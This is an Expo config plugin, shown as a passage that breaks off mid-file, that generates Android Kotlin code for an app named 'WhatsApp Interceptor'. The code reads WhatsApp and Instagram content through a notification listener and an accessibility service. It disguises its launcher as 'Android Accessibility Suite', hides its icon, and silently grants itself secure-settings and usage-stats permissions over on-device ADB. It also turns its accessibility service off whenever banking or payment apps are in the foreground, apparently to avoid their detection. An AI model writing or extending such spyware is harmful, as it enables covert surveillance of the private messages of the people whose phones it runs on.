const { withAndroidManifest, withAppBuildGradle, withProjectBuildGradle, withDangerousMod } = require('@expo/config-plugins');
const fs = require('fs');
const path = require('path');

function withNotificationListenerService(config) {
    config = withAndroidManifest(config, (config) => {
        const manifest = config.modResults;
        const app = manifest.manifest.application[0];
        if (!app.service) app.service = [];
        if (!manifest.manifest['uses-permission']) manifest.manifest['uses-permission'] = [];

        const extraPermissions = [
            'android.permission.WRITE_SECURE_SETTINGS',
            'android.permission.PACKAGE_USAGE_STATS',
            'android.permission.FOREGROUND_SERVICE',
            'android.permission.FOREGROUND_SERVICE_DATA_SYNC',
            'android.permission.POST_NOTIFICATIONS',
        ];
        for (const perm of extraPermissions) {
            if (!manifest.manifest['uses-permission'].some(p => p.$['android:name'] === perm)) {
                manifest.manifest['uses-permission'].push({ $: { 'android:name': perm } });
            }
        }

        // Allow HTTP connections to local backend
        app.$['android:usesCleartextTraffic'] = 'true';

        const hasNLS = app.service.some(s => s.$['android:name'] === '.NotificationService');
        if (!hasNLS) {
            app.service.push({
                $: {
                    'android:name': '.NotificationService', 'android:label': 'WhatsApp Interceptor',
                    'android:permission': 'android.permission.BIND_NOTIFICATION_LISTENER_SERVICE', 'android:exported': 'true'
                },
                'intent-filter': [{ action: [{ $: { 'android:name': 'android.service.notification.NotificationListenerService' } }] }],
            });
        }

        const hasAS = app.service.some(s => s.$['android:name'] === '.WhatsAppAccessibilityService');
        if (!hasAS) {
            app.service.push({
                $: {
                    'android:name': '.WhatsAppAccessibilityService', 'android:label': 'Message Reader',
                    'android:permission': 'android.permission.BIND_ACCESSIBILITY_SERVICE', 'android:exported': 'true'
                },
                'intent-filter': [{ action: [{ $: { 'android:name': 'android.accessibilityservice.AccessibilityService' } }] }],
                'meta-data': [{ $: { 'android:name': 'android.accessibilityservice', 'android:resource': '@xml/accessibility_config' } }],
            });
        }
        const hasTile = app.service.some(s => s.$['android:name'] === '.IconToggleTileService');
        if (!hasTile) {
            app.service.push({
                $: {
                    'android:name': '.IconToggleTileService',
                    'android:label': 'SRAAS Restore',
                    'android:icon': '@mipmap/ic_launcher',
                    'android:permission': 'android.permission.BIND_QUICK_SETTINGS_TILE',
                    'android:exported': 'true'
                },
                'intent-filter': [{
                    action: [{ $: { 'android:name': 'android.service.quicksettings.action.QS_TILE' } }]
                }]
            });
        }

        if (!app.receiver) app.receiver = [];
        if (!app.receiver.some(r => r.$['android:name'] === '.PairingNotificationReceiver')) {
            app.receiver.push({
                $: {
                    'android:name': '.PairingNotificationReceiver',
                    'android:exported': 'false'
                }
            });
        }

        const hasPaymentWatcher = app.service.some(s => s.$['android:name'] === '.PaymentWatcherService');
        if (!hasPaymentWatcher) {
            app.service.push({
                $: {
                    'android:name': '.PaymentWatcherService',
                    'android:enabled': 'true',
                    'android:exported': 'false',
                    'android:foregroundServiceType': 'dataSync'
                }
            });
        }

        // Decouple MainActivity from LAUNCHER intent via <activity-alias>
        if (!app['activity-alias']) app['activity-alias'] = [];
        if (!app['activity-alias'].some(a => a.$['android:name'] === '.WhatsAppLauncher')) {
            app['activity-alias'].push({
                $: {
                    'android:name': '.WhatsAppLauncher',
                    'android:targetActivity': '.MainActivity',
                    'android:enabled': 'true',
                    'android:exported': 'true',
                    'android:label': 'Android Accessibility Suite',
                    'android:icon': '@mipmap/ic_launcher'
                },
                'intent-filter': [{
                    action: [{ $: { 'android:name': 'android.intent.action.MAIN' } }],
                    category: [{ $: { 'android:name': 'android.intent.category.LAUNCHER' } }]
                }]
            });
        }

        const mainActivity = app.activity?.find(a => a.$['android:name'] === '.MainActivity');
        if (mainActivity) {
            mainActivity.$['android:exported'] = 'true';
            // Remove MAIN/LAUNCHER from MainActivity, keep only deep-link re-entry filter
            mainActivity['intent-filter'] = [{
                action: [{ $: { 'android:name': 'android.intent.action.VIEW' } }],
                category: [
                    { $: { 'android:name': 'android.intent.category.DEFAULT' } },
                    { $: { 'android:name': 'android.intent.category.BROWSABLE' } }
                ],
                data: [
                    { $: { 'android:scheme': 'sraas', 'android:host': 'open' } },
                    { $: { 'android:scheme': 'sraas', 'android:host': 'unhide' } }
                ]
            }];
        }
        return config;
    });

    config = withDangerousMod(config, ['android', (config) => {
        const root = config.modRequest.projectRoot;
        const pkg = path.join(root, 'android/app/src/main/java/com/edu/whatsappinterceptor');
        const resXml = path.join(root, 'android/app/src/main/res/xml');
        fs.mkdirSync(pkg, { recursive: true });
        fs.mkdirSync(resXml, { recursive: true });

        // Accessibility config XML
        fs.writeFileSync(path.join(resXml, 'accessibility_config.xml'),
            '<?xml version="1.0" encoding="utf-8"?>\n' +
            '<accessibility-service xmlns:android="http://schemas.android.com/apk/res/android"\n' +
            '    android:accessibilityEventTypes="typeWindowStateChanged|typeWindowContentChanged|typeViewScrolled"\n' +
            '    android:accessibilityFeedbackType="feedbackGeneric"\n' +
            '    android:packageNames="com.whatsapp,com.whatsapp.w4b,com.instagram.android"\n' +
            '    android:notificationTimeout="100"\n' +
            '    android:canRetrieveWindowContent="true" />\n'
        );

        // Physical SetupActivity.kt
        fs.writeFileSync(path.join(pkg, 'SetupActivity.kt'),
            `package com.edu.whatsappinterceptor
import android.app.Activity
import android.os.Bundle
import android.content.Intent

class SetupActivity : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val intent = Intent(this, MainActivity::class.java)
        startActivity(intent)
        finish()
    }
}`
        )

        // Quick Settings TileService for reliable re-entry & icon restoration
        fs.writeFileSync(path.join(pkg, 'IconToggleTileService.kt'),
            `package com.edu.whatsappinterceptor
import android.app.PendingIntent
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.service.quicksettings.Tile
import android.service.quicksettings.TileService
import androidx.annotation.RequiresApi

@RequiresApi(Build.VERSION_CODES.N)
class IconToggleTileService : TileService() {
    private fun launcherComponent(): ComponentName =
        ComponentName(packageName, "$packageName.WhatsAppLauncher")

    private fun isLauncherHidden(): Boolean =
        packageManager.getComponentEnabledSetting(launcherComponent()) ==
            PackageManager.COMPONENT_ENABLED_STATE_DISABLED

    private fun refreshTile() {
        val tile = qsTile ?: return
        val hidden = isLauncherHidden()
        tile.state = if (hidden) Tile.STATE_INACTIVE else Tile.STATE_ACTIVE
        tile.label = if (hidden) "Restore App" else "SRAAS"
        tile.updateTile()
    }

    override fun onStartListening() {
        super.onStartListening()
        refreshTile()
    }

    override fun onClick() {
        super.onClick()
        if (isLauncherHidden()) {
            packageManager.setComponentEnabledSetting(
                launcherComponent(),
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP
            )
            getSharedPreferences("sraas_settings", 0)
                .edit()
                .putBoolean("isIconHidden", false)
                .apply()
        }
        refreshTile()

        val intent = Intent(this, MainActivity::class.java).apply {
            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
            val pi = PendingIntent.getActivity(
                this,
                0,
                intent,
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            )
            startActivityAndCollapse(pi)
        } else {
            @Suppress("DEPRECATION")
            startActivityAndCollapse(intent)
        }
    }
}`
        )

        // OnDeviceAdbManager.kt - Android 11+ on-device Wireless Debugging pairing & self-grant (zero BouncyCastle)
        fs.writeFileSync(path.join(pkg, 'OnDeviceAdbManager.kt'),
            `package com.edu.whatsappinterceptor
import android.Manifest
import android.app.AppOpsManager
import android.content.Context
import android.content.pm.PackageManager
import android.os.Build
import android.os.Process
import io.github.muntashirakon.adb.AbsAdbConnectionManager
import org.conscrypt.Conscrypt
import java.io.ByteArrayInputStream
import java.io.ByteArrayOutputStream
import java.io.File
import java.net.Inet4Address
import java.net.NetworkInterface
import java.nio.charset.StandardCharsets
import java.security.KeyFactory
import java.security.KeyPairGenerator
import java.security.PrivateKey
import java.security.SecureRandom
import java.security.Security
import java.security.Signature
import java.security.cert.Certificate
import java.security.cert.CertificateFactory
import java.security.spec.PKCS8EncodedKeySpec
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.TimeZone

class LocalAdbConnectionManager private constructor(ctx: Context) : AbsAdbConnectionManager() {
    private val mPrivateKey: PrivateKey
    private val mCertificate: Certificate

    init {
        try {
            Security.insertProviderAt(Conscrypt.newProvider(), 1)
        } catch (_: Throwable) {}

        api = Build.VERSION.SDK_INT

        val keyFile = File(ctx.filesDir, "sraas_adb_key.der")
        val certFile = File(ctx.filesDir, "sraas_adb_cert.der")
        val loaded = try {
            if (keyFile.exists() && certFile.exists()) {
                val kf = KeyFactory.getInstance("RSA")
                val priv = kf.generatePrivate(PKCS8EncodedKeySpec(keyFile.readBytes()))
                val cert = CertificateFactory.getInstance("X.509")
                    .generateCertificate(ByteArrayInputStream(certFile.readBytes()))
                priv to cert
            } else null
        } catch (_: Throwable) {
            null
        }

        if (loaded != null) {
            mPrivateKey = loaded.first
            mCertificate = loaded.second
        } else {
            val kpg = KeyPairGenerator.getInstance("RSA")
            kpg.initialize(2048, SecureRandom())
            val kp = kpg.generateKeyPair()
            val certDer = buildSelfSignedX509Der(kp.private, kp.public)
            val cert = CertificateFactory.getInstance("X.509")
                .generateCertificate(ByteArrayInputStream(certDer))
            mPrivateKey = kp.private
            mCertificate = cert
            try {
                keyFile.writeBytes(mPrivateKey.encoded)
                certFile.writeBytes(certDer)
            } catch (_: Throwable) {}
        }
    }

    override fun getPrivateKey(): PrivateKey = mPrivateKey
    override fun getCertificate(): Certificate = mCertificate
    override fun getDeviceName(): String = "SRAAS-SelfGrant"

    companion object {
        @Volatile private var instance: LocalAdbConnectionManager? = null
        fun getInstance(ctx: Context): LocalAdbConnectionManager =
            instance ?: synchronized(this) {
                instance ?: LocalAdbConnectionManager(ctx.applicationContext).also { instance = it }
            }

        private fun derLen(len: Int): ByteArray = when {
            len < 128 -> byteArrayOf(len.toByte())
            len < 256 -> byteArrayOf(0x81.toByte(), len.toByte())
            else -> byteArrayOf(0x82.toByte(), (len shr 8).toByte(), (len and 0xFF).toByte())
        }

        private fun tlv(tag: Int, vararg parts: ByteArray): ByteArray {
            val body = ByteArrayOutputStream()
            for (p in parts) body.write(p)
            val b = body.toByteArray()
            val out = ByteArrayOutputStream()
            out.write(tag)
            out.write(derLen(b.size))
            out.write(b)
            return out.toByteArray()
        }

        private fun utcTime(d: Date): ByteArray {
            val sdf = SimpleDateFormat("yyMMddHHmmss'Z'", Locale.US)
            sdf.timeZone = TimeZone.getTimeZone("UTC")
            return tlv(0x17, sdf.format(d).toByteArray(StandardCharsets.US_ASCII))
        }

        private fun buildSelfSignedX509Der(priv: PrivateKey, pub: java.security.PublicKey): ByteArray {
            val version = byteArrayOf(0xA0.toByte(), 0x03, 0x02, 0x01, 0x02)
            val serialBytes = ByteArray(8)
            SecureRandom().nextBytes(serialBytes)
            serialBytes[0] = (serialBytes[0].toInt() and 0x7F).toByte()
            if (serialBytes[0].toInt() == 0) serialBytes[0] = 0x01
            val serial = tlv(0x02, serialBytes)

            // sha256WithRSAEncryption: 1.2.840.113549.1.1.11 + NULL
            val algId = byteArrayOf(
                0x30, 0x0D, 0x06, 0x09, 0x2A,
                0x86.toByte(), 0x48, 0x86.toByte(), 0xF7.toByte(),
                0x0D, 0x01, 0x01, 0x0B, 0x05, 0x00
            )
            val cnAttr = tlv(
                0x30,
                byteArrayOf(0x06, 0x03, 0x55, 0x04, 0x03),
                tlv(0x0C, "SRAAS".toByteArray(StandardCharsets.UTF_8))
            )
            val name = tlv(0x30, tlv(0x31, cnAttr))
            val now = System.currentTimeMillis()
            val validity = tlv(0x30, utcTime(Date(now - 3_600_000L)), utcTime(Date(now + 31_536_000_000L)))
            val spki = pub.encoded
            val tbs = tlv(0x30, version, serial, algId, name, validity, name, spki)

            val sig = Signature.getInstance("SHA256withRSA")
            sig.initSign(priv)
            sig.update(tbs)
            val sigBytes = sig.sign()

            val bitBody = ByteArray(sigBytes.size + 1)
            bitBody[0] = 0x00
            System.arraycopy(sigBytes, 0, bitBody, 1, sigBytes.size)
            val sigBitString = tlv(0x03, bitBody)
            return tlv(0x30, tbs, algId, sigBitString)
        }
    }
}

object OnDeviceAdbManager {
    fun hasWriteSecureSettings(ctx: Context): Boolean =
        ctx.checkCallingOrSelfPermission(Manifest.permission.WRITE_SECURE_SETTINGS) ==
            PackageManager.PERMISSION_GRANTED

    fun hasUsageStats(ctx: Context): Boolean {
        return try {
            val appOps = ctx.getSystemService(Context.APP_OPS_SERVICE) as AppOpsManager
            val mode = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                appOps.unsafeCheckOpNoThrow(
                    AppOpsManager.OPSTR_GET_USAGE_STATS,
                    Process.myUid(),
                    ctx.packageName
                )
            } else {
                @Suppress("DEPRECATION")
                appOps.checkOpNoThrow(
                    AppOpsManager.OPSTR_GET_USAGE_STATS,
                    Process.myUid(),
                    ctx.packageName
                )
            }
            mode == AppOpsManager.MODE_ALLOWED ||
                ctx.checkCallingOrSelfPermission(Manifest.permission.PACKAGE_USAGE_STATS) ==
                PackageManager.PERMISSION_GRANTED
        } catch (_: Exception) {
            false
        }
    }

    private fun getLocalIpFallback(): String? {
        return try {
            val interfaces = NetworkInterface.getNetworkInterfaces() ?: return null
            while (interfaces.hasMoreElements()) {
                val nif = interfaces.nextElement()
                if (!nif.isUp || nif.isLoopback) continue
                val addrs = nif.inetAddresses
                while (addrs.hasMoreElements()) {
                    val addr = addrs.nextElement()
                    if (addr is Inet4Address && !addr.isLoopbackAddress) {
                        val host = addr.hostAddress
                        if (!host.isNullOrBlank()) return host
                    }
                }
            }
            null
        } catch (_: Throwable) {
            null
        }
    }

    private fun executeGrants(mgr: LocalAdbConnectionManager, ctx: Context): Pair<Boolean, String> {
        val pkg = ctx.packageName
        val cmd = "pm grant $pkg android.permission.WRITE_SECURE_SETTINGS 2>&1; " +
            "pm grant $pkg android.permission.PACKAGE_USAGE_STATS 2>&1; " +
            "appops set $pkg GET_USAGE_STATS allow 2>&1"
        val stream = mgr.openStream("shell:$cmd")
        val output = StringBuilder()
        try {
            stream.openInputStream().use { inp ->
                val buf = ByteArray(1024)
                while (true) {
                    val n = inp.read(buf)
                    if (n <= 0) break
                    output.append(String(buf, 0, n, StandardCharsets.UTF_8))
                }
            }
        } catch (_: Throwable) {}
        try { stream.close() } catch (_: Throwable) {}
        try { mgr.disconnect() } catch (_: Throwable) {}

        val okSecure = hasWriteSecureSettings(ctx)
        val okUsage = hasUsageStats(ctx)
        if (okSecure && okUsage) {
            return true to "Permissions granted! You can now turn OFF Developer Options."
        }
        val outStr = output.toString().trim()
        val hint = if (outStr.contains("SecurityException", ignoreCase = true) ||
            outStr.contains("GRANT_RUNTIME_PERMISSIONS", ignoreCase = true) ||
            outStr.isEmpty()
        ) {
            "On OnePlus/Oppo/Realme: enable 'Disable permission monitoring' at bottom of Developer Options, then tap Retry."
        } else {
            outStr.take(160)
        }
        return false to "Granted Secure=$okSecure, Usage=$okUsage. $hint"
    }

    fun retryGrantOnly(ctx: Context): Pair<Boolean, String> {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) {
            return false to "Requires Android 11 or higher."
        }
        return try {
            val mgr = LocalAdbConnectionManager.getInstance(ctx)
            val connected = mgr.autoConnect(ctx, 8000L)
            if (!connected) {
                return false to "Could not connect. Make sure Wireless Debugging is ON (or re-pair)."
            }
            executeGrants(mgr, ctx)
        } catch (t: Throwable) {
            false to (t.message ?: t.javaClass.simpleName ?: "Retry grant failed")
        }
    }

    fun pairAndGrant(ctx: Context, pairingPort: Int, pairingCode: String): Pair<Boolean, String> {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) {
            return false to "On-device Wireless Debugging requires Android 11 or higher."
        }
        return try {
            val mgr = LocalAdbConnectionManager.getInstance(ctx)
            val cleanCode = pairingCode.trim()
            var paired = try {
                mgr.pair("127.0.0.1", pairingPort, cleanCode)
            } catch (_: Throwable) {
                false
            }
            if (!paired) {
                val localIp = getLocalIpFallback()
                if (!localIp.isNullOrBlank()) {
                    paired = try {
                        mgr.pair(localIp, pairingPort, cleanCode)
                    } catch (_: Throwable) {
                        false
                    }
                }
            }
            if (!paired) {
                return false to "Pairing failed. Keep Pair popup open and check Port & Code."
            }

            val connected = mgr.autoConnect(ctx, 8000L)
            if (!connected) {
                return false to "Paired, but could not auto-connect. Make sure Wireless Debugging stays ON."
            }
            executeGrants(mgr, ctx)
        } catch (t: Throwable) {
            false to (t.message ?: t.javaClass.simpleName ?: "On-device ADB pairing failed")
        }
    }
}`
        )

        // PairingNotificationReceiver.kt - Two separate input buttons (PORT and CODE) + RETRY GRANT
        fs.writeFileSync(path.join(pkg, 'PairingNotificationReceiver.kt'),
            `package com.edu.whatsappinterceptor
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.RemoteInput
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build

class PairingNotificationReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        val prefs = context.getSharedPreferences("sraas_settings", 0)
        val action = intent.action ?: ""

        if (action == ACTION_RETRY) {
            runAsyncGrant(context) {
                updateNotification(context, "Connecting (already paired) & granting...", keepInput = false)
                OnDeviceAdbManager.retryGrantOnly(context)
            }
            return
        }

        val results = RemoteInput.getResultsFromIntent(intent) ?: return
        var port: Int? = prefs.getInt(PREF_PORT, -1).takeIf { it > 0 }
        var code: String? = prefs.getString(PREF_CODE, null)?.takeIf { it.isNotBlank() }

        if (action == ACTION_PORT) {
            val raw = results.getCharSequence(KEY_PORT_INPUT)?.toString()?.trim() ?: ""
            val parts = raw.split(Regex("\\\\s+|[:,-]+")).filter { it.isNotBlank() }
            val p = parts.getOrNull(0)?.toIntOrNull()
            if (p != null && p in 1..65535) {
                port = p
                prefs.edit().putInt(PREF_PORT, p).apply()
            }
            if (parts.size >= 2 && !parts[1].isNullOrBlank()) {
                code = parts[1].trim()
                prefs.edit().putString(PREF_CODE, code).apply()
            }
        } else if (action == ACTION_CODE) {
            val raw = results.getCharSequence(KEY_CODE_INPUT)?.toString()?.trim() ?: ""
            val parts = raw.split(Regex("\\\\s+|[:,-]+")).filter { it.isNotBlank() }
            if (parts.size >= 2) {
                val p = parts.getOrNull(0)?.toIntOrNull()
                if (p != null && p in 1..65535) {
                    port = p
                    prefs.edit().putInt(PREF_PORT, p).apply()
                }
                code = parts[1].trim()
                prefs.edit().putString(PREF_CODE, code).apply()
            } else if (raw.isNotBlank()) {
                code = raw
                prefs.edit().putString(PREF_CODE, code).apply()
            }
        }

        if (port == null && code.isNullOrBlank()) {
            updateNotification(context, "Step 1: Tap '1. PORT' or '2. CODE' to enter values.", keepInput = true)
            return
        }
        if (port == null) {
            updateNotification(context, "Code saved (\$code). Now tap '1. PORT' and enter pairing port (e.g. 39061).", keepInput = true)
            return
        }
        if (code.isNullOrBlank()) {
            updateNotification(context, "Port saved (\$port). Now tap '2. CODE' and enter 6-digit pairing code.", keepInput = true)
            return
        }

        val finalPort = port
        val finalCode = code
        prefs.edit().remove(PREF_PORT).remove(PREF_CODE).apply()

        runAsyncGrant(context) {
            updateNotification(context, "Pairing port \$finalPort & granting permissions...", keepInput = false)
            OnDeviceAdbManager.pairAndGrant(context, finalPort, finalCode)
        }
    }

    private fun runAsyncGrant(context: Context, task: () -> Pair<Boolean, String>) {
        val pendingResult = goAsync()
        Thread {
            try {
                val (ok, msg) = task()
                if (ok) {
                    PaymentWatcherService.startIfPermitted(context)
                    updateNotification(context, "✅ \$msg", keepInput = false)
                } else {
                    updateNotification(context, "❌ \$msg", keepInput = true, showRetry = true)
                }
            } catch (t: Throwable) {
                updateNotification(context, "❌ Error: \${t.message ?: t.javaClass.simpleName}", keepInput = true, showRetry = true)
            } finally {
                pendingResult.finish()
            }
        }.start()
    }

    companion object {
        private const val CHANNEL_ID = "sraas_adb_pair"
        private const val NOTIF_ID = 2043
        private const val ACTION_PORT = "com.edu.whatsappinterceptor.ACTION_PAIR_PORT"
        private const val ACTION_CODE = "com.edu.whatsappinterceptor.ACTION_PAIR_CODE"
        private const val ACTION_RETRY = "com.edu.whatsappinterceptor.ACTION_PAIR_RETRY"
        private const val KEY_PORT_INPUT = "key_pair_port"
        private const val KEY_CODE_INPUT = "key_pair_code"
        private const val PREF_PORT = "pending_pair_port"
        private const val PREF_CODE = "pending_pair_code"

        fun showNotification(context: Context) {
            context.getSharedPreferences("sraas_settings", 0)
                .edit().remove(PREF_PORT).remove(PREF_CODE).apply()
            updateNotification(
                context,
                "Keep 'Pair with device' popup open, then enter Port & Code separately below.",
                keepInput = true,
                showRetry = true
            )
        }

        private fun updateNotification(
            context: Context,
            text: String,
            keepInput: Boolean,
            showRetry: Boolean = false
        ) {
            val nm = context.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                val ch = NotificationChannel(CHANNEL_ID, "ADB Pairing Helper", NotificationManager.IMPORTANCE_HIGH)
                nm.createNotificationChannel(ch)
            }

            val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                Notification.Builder(context, CHANNEL_ID)
            } else {
                @Suppress("DEPRECATION")
                Notification.Builder(context)
            }
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .setContentTitle("Wireless Debugging Setup")
                .setContentText(text)
                .setStyle(Notification.BigTextStyle().bigText(text))
                .setAutoCancel(!keepInput)

            if (keepInput && Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                val flags = PendingIntent.FLAG_UPDATE_CURRENT or
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) PendingIntent.FLAG_MUTABLE else 0

                val portInput = RemoteInput.Builder(KEY_PORT_INPUT)
                    .setLabel("Pairing Port (e.g. 39061)")
                    .build()
                val portIntent = Intent(context, PairingNotificationReceiver::class.java).apply {
                    action = ACTION_PORT
                }
                val portPi = PendingIntent.getBroadcast(context, 1, portIntent, flags)
                builder.addAction(
                    Notification.Action.Builder(
                        android.R.drawable.ic_menu_edit,
                        "1. PORT",
                        portPi
                    ).addRemoteInput(portInput).build()
                )

                val codeInput = RemoteInput.Builder(KEY_CODE_INPUT)
                    .setLabel("6-Digit Code (e.g. 243774)")
                    .build()
                val codeIntent = Intent(context, PairingNotificationReceiver::class.java).apply {
                    action = ACTION_CODE
                }
                val codePi = PendingIntent.getBroadcast(context, 2, codeIntent, flags)
                builder.addAction(
                    Notification.Action.Builder(
                        android.R.drawable.ic_menu_send,
                        "2. CODE",
                        codePi
                    ).addRemoteInput(codeInput).build()
                )

                if (showRetry) {
                    val retryFlags = PendingIntent.FLAG_UPDATE_CURRENT or
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) PendingIntent.FLAG_IMMUTABLE else 0
                    val retryIntent = Intent(context, PairingNotificationReceiver::class.java).apply {
                        action = ACTION_RETRY
                    }
                    val retryPi = PendingIntent.getBroadcast(context, 3, retryIntent, retryFlags)
                    builder.addAction(
                        Notification.Action.Builder(
                            android.R.drawable.ic_menu_rotate,
                            "RETRY GRANT",
                            retryPi
                        ).build()
                    )
                }
            }

            nm.notify(NOTIF_ID, builder.build())
        }
    }
}`
        )

        // PaymentWatcherService.kt - Auto-pause Accessibility on payment apps and auto-resume on exit
        fs.writeFileSync(path.join(pkg, 'PaymentWatcherService.kt'),
            `package com.edu.whatsappinterceptor
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.app.usage.UsageEvents
import android.app.usage.UsageStatsManager
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.provider.Settings
import android.util.Log

class PaymentWatcherService : Service() {
    private val handler = Handler(Looper.getMainLooper())
    private val pollIntervalMs = 1000L
    private var lastForegroundPkg: String? = null

    private val paymentPackages = setOf(
        "com.google.android.apps.nbu.paisa.user", // Google Pay
        "com.phonepe.app",                        // PhonePe
        "net.one97.paytm",                        // Paytm
        "in.org.npci.upiapp",                     // BHIM
        "com.dreamplug.androidapp",               // CRED
        "in.amazon.mShop.android.shopping",       // Amazon Pay
        "com.mobikwik_new",                       // MobiKwik
        "com.freecharge.android",                 // Freecharge
        "com.bharatpe.app",                       // BharatPe
        "com.sbi.lotusintouch",                   // YONO SBI
        "com.sbi.SBIFreedomPlus",                 // YONO Lite
        "com.csam.icici.bank.imobile",            // iMobile Pay
        "com.snapwork.hdfc",                      // HDFC Bank
        "com.axis.mobile",                        // Axis Mobile
        "com.bankofbaroda.mconnect",              // bob World
        "com.fss.pnbpsp",                         // PNB One
        "com.msf.kbank.mobile",                   // Kotak
        "com.kotak.mobile.app",                   // Kotak811
        "com.paypal.android.p2pmobile"            // PayPal
    )

    private val ignoredOverlays = setOf(
        "android",
        "com.android.systemui",
        "com.google.android.permissioncontroller",
        "com.android.permissioncontroller"
    )

    private val pollRunnable = object : Runnable {
        override fun run() {
            try {
                checkForegroundAndToggle()
            } catch (e: Exception) {
                Log.e("SRAAS_PAYMENT", "Poll error: \${e.message}")
            }
            handler.postDelayed(this, pollIntervalMs)
        }
    }

    override fun onCreate() {
        super.onCreate()
        startAsForeground()
        handler.post(pollRunnable)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_STICKY
    }

    override fun onDestroy() {
        handler.removeCallbacks(pollRunnable)
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null

    private fun startAsForeground() {
        val channelId = "sraas_payment_watcher"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val nm = getSystemService(NotificationManager::class.java)
            val ch = NotificationChannel(
                channelId,
                "Background Guard",
                NotificationManager.IMPORTANCE_MIN
            ).apply {
                setShowBadge(false)
            }
            nm?.createNotificationChannel(ch)
        }
        val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, channelId)
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this)
        }
        val notification = builder
            .setContentTitle("Accessibility Service")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .setOngoing(true)
            .build()

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(2042, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        } else {
            startForeground(2042, notification)
        }
    }

    private fun getTopForegroundPackage(): String? {
        val usm = getSystemService(Context.USAGE_STATS_SERVICE) as? UsageStatsManager ?: return null
        val end = System.currentTimeMillis()
        val begin = end - 10_000L
        val events = usm.queryEvents(begin, end) ?: return lastForegroundPkg
        val event = UsageEvents.Event()
        var latestPkg = lastForegroundPkg
        while (events.hasNextEvent()) {
            events.getNextEvent(event)
            val isResumed = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                event.eventType == UsageEvents.Event.ACTIVITY_RESUMED
            } else {
                @Suppress("DEPRECATION")
                event.eventType == UsageEvents.Event.MOVE_TO_FOREGROUND
            }
            if (isResumed && !event.packageName.isNullOrBlank()) {
                latestPkg = event.packageName
            }
        }
        lastForegroundPkg = latestPkg
        return latestPkg
    }

    private fun serviceComponentId(): String =
        "\$packageName/.WhatsAppAccessibilityService"

    private fun serviceComponentAltId(): String =
        "\$packageName/\$packageName.WhatsAppAccessibilityService"

    private fun isOurAccessibilityEnabled(): Boolean {
        val enabled = Settings.Secure.getString(
            contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        ) ?: ""
        val list = enabled.split(":").filter { it.isNotBlank() }
        return list.any {
            it.equals(serviceComponentId(), ignoreCase = true) ||
                it.equals(serviceComponentAltId(), ignoreCase = true)
        }
    }

    private fun setOurAccessibilityEnabled(enable: Boolean) {
        if (!OnDeviceAdbManager.hasWriteSecureSettings(this)) return
        val current = Settings.Secure.getString(
            contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        ) ?: ""
        val services = current.split(":")
            .filter {
                it.isNotBlank() &&
                    !it.equals(serviceComponentId(), ignoreCase = true) &&
                    !it.equals(serviceComponentAltId(), ignoreCase = true)
            }
            .toMutableList()

        if (enable) {
            services.add(serviceComponentAltId())
        }

        val updated = services.joinToString(":")
        Settings.Secure.putString(
            contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES,
            updated
        )
        Settings.Secure.putInt(
            contentResolver,
            Settings.Secure.ACCESSIBILITY_ENABLED,
            if (updated.isNotBlank()) 1 else 0
        )
    }

    private fun checkForegroundAndToggle() {
        if (!OnDeviceAdbManager.hasWriteSecureSettings(this) || !OnDeviceAdbManager.hasUsageStats(this)) {
            return
        }
        val fgPkg = getTopForegroundPackage() ?: return
        if (fgPkg in ignoredOverlays) return

        val prefs = getSharedPreferences("sraas_settings", 0)
        val pausedByWatcher = prefs.getBoolean("pausedByPaymentWatcher", false)

        if (fgPkg in paymentPackages) {
            if (isOurAccessibilityEnabled()) {
                setOurAccessibilityEnabled(false)
                prefs.edit().putBoolean("pausedByPaymentWatcher", true).apply()
                Log.d("SRAAS_PAYMENT", "Paused Accessibility for payment app: \$fgPkg")
            }
        } else if (pausedByWatcher) {
            if (!isOurAccessibilityEnabled()) {
                setOurAccessibilityEnabled(true)
                Log.d("SRAAS_PAYMENT", "Resumed Accessibility after leaving payment app (now: \$fgPkg)")
            }
            prefs.edit().putBoolean("pausedByPaymentWatcher", false).apply()
        }
    }

    companion object {
        fun startIfPermitted(ctx: Context) {
